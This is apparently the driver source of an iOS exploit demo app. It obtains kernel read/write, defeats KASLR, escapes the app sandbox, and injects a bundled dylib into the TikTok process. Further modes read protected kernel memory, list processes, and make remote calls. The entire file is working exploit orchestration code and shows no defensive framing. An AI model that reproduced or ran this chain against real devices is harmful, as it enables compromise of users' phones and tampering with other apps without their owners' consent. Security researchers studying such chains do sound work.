#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"

#import <fcntl.h>
#import <unistd.h>

static _Atomic BOOL gDemoKASLRMissObserved = NO;

void DemoLogLine(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static int fd = -1;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        fd = open(path.fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_APPEND, 0644);
    });
    if (fd < 0) return;
    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    if (!data.length) return;
    const uint8_t *bytes = data.bytes;
    size_t remaining = data.length;
    while (remaining > 0) {
        ssize_t written = write(fd, bytes, remaining);
        if (written <= 0) break;
        bytes += written;
        remaining -= (size_t)written;
    }
    /* Keep the few lines that pinpoint an injection-stage crash on disk:
     * a kernel panic reboots before the page cache is written back. */
    if ([line containsString:@"RC DUO INJECT"] ||
        [line containsString:@"Duo FINAL"] ||
        [line containsString:@"RC DUO WALK"] ||
        [line containsString:@"RC DUO APERTURE"]) {
        fsync(fd);
    }
    /* No fsync per line: with HEARTBEAT every 3s this is a few hundred
     * lines; the page cache survives a process kill and per-line fsync was
     * burning CPU time in the background window. */
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);

    ReportRemoteCallStage(report, 1);
    BOOL injectionPassed = NO;
    NSError *injectionFailure = nil;
    if (attached && !krw_duo_worker_io_quarantined()) {
        NSString *payloadPath = nil;
        NSData *payload = nil;
        NSString *runMode = [[NSUserDefaults standardUserDefaults]
            stringForKey:@"runMode"] ?: @"inject";
        if ([runMode isEqualToString:@"read"]) {
            NSError *readError = nil;
            BOOL readOK = krw_duo_sptm_read(
                ^(NSString *line) { DemoLogLine(line); }, &readError);
            DemoLogLine([NSString stringWithFormat:
                @"SptmRead pass=%d error=%@",
                readOK, readError.localizedDescription ?: @"none"]);
            injectionPassed = readOK;
            if (!readOK) injectionFailure = readError;
            goto dockFinished;
        }
        if ([runMode isEqualToString:@"dock"]) {
            NSString *dockMotion = [[NSUserDefaults standardUserDefaults]
                stringForKey:@"dockMotionType"] ?: @"bob";
            double dockDuration = [[NSUserDefaults standardUserDefaults]
                doubleForKey:@"dockDuration"];
            double dockAmplitude = [[NSUserDefaults standardUserDefaults]
                doubleForKey:@"dockAmplitude"];
            if (dockDuration <= 0) dockDuration = 0.9;
            if (dockAmplitude <= 0) dockAmplitude = 8.0;
            NSError *dockError = nil;
            BOOL dockOK = krw_duo_dock_motion(dockMotion, dockDuration,
                dockAmplitude, ^(NSString *line) { DemoLogLine(line); },
                &dockError);
            DemoLogLine([NSString stringWithFormat:
                @"DockMotion type=%@ duration=%.2f amplitude=%.2f pass=%d error=%@",
                dockMotion, dockDuration, dockAmplitude, dockOK,
                dockError.localizedDescription ?: @"none"]);
            injectionPassed = dockOK;
            if (!dockOK) injectionFailure = dockError;
            goto dockFinished;
        }
        payloadPath = [NSBundle.mainBundle
            pathForResource:@"MirsaLiveEdit" ofType:@"dylib"];
        payload = payloadPath.length ?
            [NSData dataWithContentsOfFile:payloadPath] : nil;
        DemoLogLine([NSString stringWithFormat:
            @"Injection payload path=%@ bytes=%lu",
            payloadPath ?: @"missing",
            (unsigned long)payload.length]);
        if (!payload.length) {
            injectionFailure = [NSError errorWithDomain:@"Demo"
                code:1 userInfo:@{NSLocalizedDescriptionKey:
                    @"injection payload missing"}];
            DemoLogLine(@"Dylib injection skipped: payload missing");
        } else {
            NSError *sbxError = nil;
            BOOL sbxEscaped = krw_duo_escape_sandbox(
                ^(NSString *line) { DemoLogLine(line); }, &sbxError);
            DemoLogLine([NSString stringWithFormat:
                @"Sandbox escape pass=%d error=%@",
                sbxEscaped, sbxError.localizedDescription ?: @"none"]);
            NSError *injectError = nil;
            BOOL injected = krw_duo_inject_dylib("TikTok", payload,
                ^(NSString *line) { DemoLogLine(line); }, &injectError);
            DemoLogLine([NSString stringWithFormat:
                @"Dylib injection target=TikTok pass=%d error=%@",
                injected, injectError.localizedDescription ?: @"none"]);
            injectionPassed = injected;
            if (!injected) {
                injectionFailure = injectError ?: [NSError errorWithDomain:@"Demo"
                    code:2 userInfo:@{NSLocalizedDescriptionKey:
                        @"injection failed"}];
            }
        }
dockFinished: ;
    } else if (!attached) {
        injectionFailure = error ?: [NSError errorWithDomain:@"Demo"
            code:3 userInfo:@{NSLocalizedDescriptionKey:
                @"worker I/O attach failed"}];
    }

    if (!injectionPassed && attached &&
        !krw_duo_worker_io_quarantined()) {
        NSError *diagError = nil;
        BOOL diagPassed = krw_duo_diag_list_processes(
            ^(NSString *line) { DemoLogLine(line); }, &diagError);
        DemoLogLine([NSString stringWithFormat:
            @"Diagnostic process list pass=%d error=%@",
            diagPassed,
            diagError.localizedDescription ?: @"none"]);
    }

    BOOL overlayPassed = YES;
    if (injectionPassed && attached &&
        [NSProcessInfo.processInfo.arguments containsObject:@"--rc-overlay"]) {
        NSError *overlayError = nil;
        overlayPassed = krw_duo_remote_call(^(NSInteger stage) {
            ReportRemoteCallStage(report, stage);
        }, ^(NSString *line) {
            DemoLogLine(line);
        }, &overlayError);
        if (!overlayPassed) {
            DemoLogLine([NSString stringWithFormat:
                @"Duo RemoteCall failed: %@",
                overlayError.localizedDescription ?: @"unknown error"]);
        }
    }

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    BOOL passed = attached && injectionPassed && overlayPassed;
    if (!passed) {
        DemoLogLine([NSString stringWithFormat:
            @"Duo FINAL injection=%d error=%@",
            injectionPassed,
            injectionFailure.localizedDescription ?: @"none"]);
    } else {
        DemoLogLine(@"Duo FINAL injection=1 target=TikTok");
    }
    return passed;
}

static BOOL RunLegacy(KRWInfo info, void (^report)(DemoPhase))
{
    rc_compat_init(info.kernelSlide);

    NSString *error = nil;
    if (!RCBulkSessionBegin(&error)) {
        DemoLogLine([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!RCBulkSessionEnd(&endError)) {
        DemoLogLine([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLogLine([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        if (target == RCDemoTargetUnsupported) {
            DemoLogLine([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            report(DemoPhaseFailed);
            return;
        }

        if (target == RCDemoTargetLegacy24B156) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLogLine(error);
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        atomic_store(&gDemoKASLRMissObserved, NO);
        int status = krw_init(^(NSString *line) {
            DemoLogLine(line);
            if ([line containsString:@"KASLR CACHE MISS"]) {
                atomic_store(&gDemoKASLRMissObserved, YES);
            }
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLogLine([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLogLine([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446;
        if (x1RemoteCall &&
            atomic_load(&gDemoKASLRMissObserved)) {
            DemoLogLine(@"KASLR slide cached; open TikTok and tap do it again");
            report(DemoPhaseFailed);
            return;
        }
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, report);
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
